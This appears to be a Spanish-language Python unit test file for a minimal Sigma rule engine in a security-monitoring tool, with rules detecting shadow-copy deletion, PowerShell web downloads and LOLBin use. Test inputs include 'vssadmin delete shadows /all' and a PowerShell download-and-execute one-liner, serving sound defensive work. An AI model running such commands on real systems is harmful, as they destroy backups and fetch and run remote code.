# SPDX-License-Identifier: Apache-2.0
"""Motor Sigma mínimo (subset stdlib) — hallazgo #1 del panel de Detection
Engineering. Evalúa reglas Sigma por EVENTO individual (sin correlación temporal,
límite honesto declarado), mapea campos Sigma→VIGÍA y emite alertas nativas."""
import unittest
from vigia_soc import sigma
from vigia_soc.model import normalize

REGLA_VSS = {
    'title': 'Vssadmin Delete Shadows',
    'id': 'r-vss', 'level': 'high',
    'logsource': {'category': 'process_creation', 'product': 'windows'},
    'detection': {
        'selection': {'CommandLine|contains|all': ['delete', 'shadows']},
        'condition': 'selection',
    },
    'tags': ['attack.impact', 'attack.t1490'],
}
REGLA_FILTRO = {
    'title': 'PowerShell Web Download', 'id': 'r-dl', 'level': 'medium',
    'logsource': {'category': 'process_creation'},
    'detection': {
        'selection': {'CommandLine|contains': 'DownloadString'},
        'filtro': {'CommandLine|contains': 'intranet.local'},
        'condition': 'selection and not filtro',
    },
}
REGLA_OF_THEM = {
    'title': 'Any LOLBin', 'id': 'r-lol', 'level': 'high',
    'logsource': {'category': 'process_creation'},
    'detection': {
        'sel_mshta': {'Image|endswith': '\\mshta.exe'},
        'sel_regsvr': {'Image|endswith': '\\regsvr32.exe'},
        'condition': '1 of sel_*',
    },
}


def _proc(cmdline='', image='C:\\Windows\\System32\\cmd.exe', host='PC'):
    return normalize({'timestamp': '2026-10-20T15:00:00Z', 'source': 'windows',
                      'kind': 'process_start', 'host': host, 'process': image,
                      'parent_process': 'explorer.exe', 'details': {'cmdline': cmdline}})


class Motor(unittest.TestCase):
    def test_contains_all(self):
        self.assertTrue(sigma.evaluar(REGLA_VSS, _proc('vssadmin delete shadows /all')))
        self.assertFalse(sigma.evaluar(REGLA_VSS, _proc('vssadmin list shadows')))

    def test_and_not_filtro(self):
        self.assertTrue(sigma.evaluar(REGLA_FILTRO, _proc('iex (New-Object Net.WebClient).DownloadString("http://x")')))
        # El filtro (intranet.local) debe suprimir el match.
        self.assertFalse(sigma.evaluar(REGLA_FILTRO, _proc('DownloadString http://intranet.local/x')))

    def test_endswith_y_1_of(self):
        self.assertTrue(sigma.evaluar(REGLA_OF_THEM, _proc(image='C:\\Windows\\System32\\mshta.exe')))
        self.assertTrue(sigma.evaluar(REGLA_OF_THEM, _proc(image='C:\\Windows\\System32\\regsvr32.exe')))
        self.assertFalse(sigma.evaluar(REGLA_OF_THEM, _proc(image='C:\\Windows\\notepad.exe')))

    def test_logsource_filtra_por_kind(self):
        # Una regla de process_creation no debe casar con un evento de otro tipo.
        ev = normalize({'timestamp': '2026-10-20T15:00:00Z', 'source': 'windows',
                        'kind': 'powershell_script', 'host': 'PC', 'details': {'texto': 'delete shadows'}})
        self.assertFalse(sigma.evaluar(REGLA_VSS, ev))


class Soporte(unittest.TestCase):
    def test_campo_no_soportado_se_declara(self):
        regla = {'title': 'x', 'id': 'x', 'logsource': {'category': 'process_creation'},
                 'detection': {'selection': {'CampoInventado': 'v'}, 'condition': 'selection'}}
        ok, motivo = sigma.soportada(regla)
        self.assertFalse(ok)
        self.assertIn('CampoInventado', motivo)

    def test_regla_valida_es_soportada(self):
        ok, _ = sigma.soportada(REGLA_VSS)
        self.assertTrue(ok)


class CargaYAML(unittest.TestCase):
    def test_carga_subset_yaml(self):
        texto = (
            'title: Vssadmin\n'
            'id: r-y\n'
            'level: high\n'
            'logsource:\n'
            '    category: process_creation\n'
            'detection:\n'
            '    selection:\n'
            '        CommandLine|contains|all:\n'
            '            - delete\n'
            '            - shadows\n'
            '    condition: selection\n'
        )
        regla = sigma.cargar(texto)
        self.assertEqual(regla['id'], 'r-y')
        self.assertTrue(sigma.evaluar(regla, _proc('vssadmin delete shadows')))


class Alertas(unittest.TestCase):
    def test_produce_alerta_vigia(self):
        alertas = sigma.alertas_sigma([REGLA_VSS], [_proc('vssadmin delete shadows')])
        self.assertEqual(len(alertas), 1)
        a = alertas[0]
        self.assertTrue(a['rule_id'].startswith('SG:'))
        self.assertEqual(a['severity'], 'ALTA')
        self.assertIn('Vssadmin', a['title'])
        self.assertTrue(1 <= a['phase'] <= 7)
        self.assertIn('id', a)


if __name__ == '__main__':
    unittest.main()
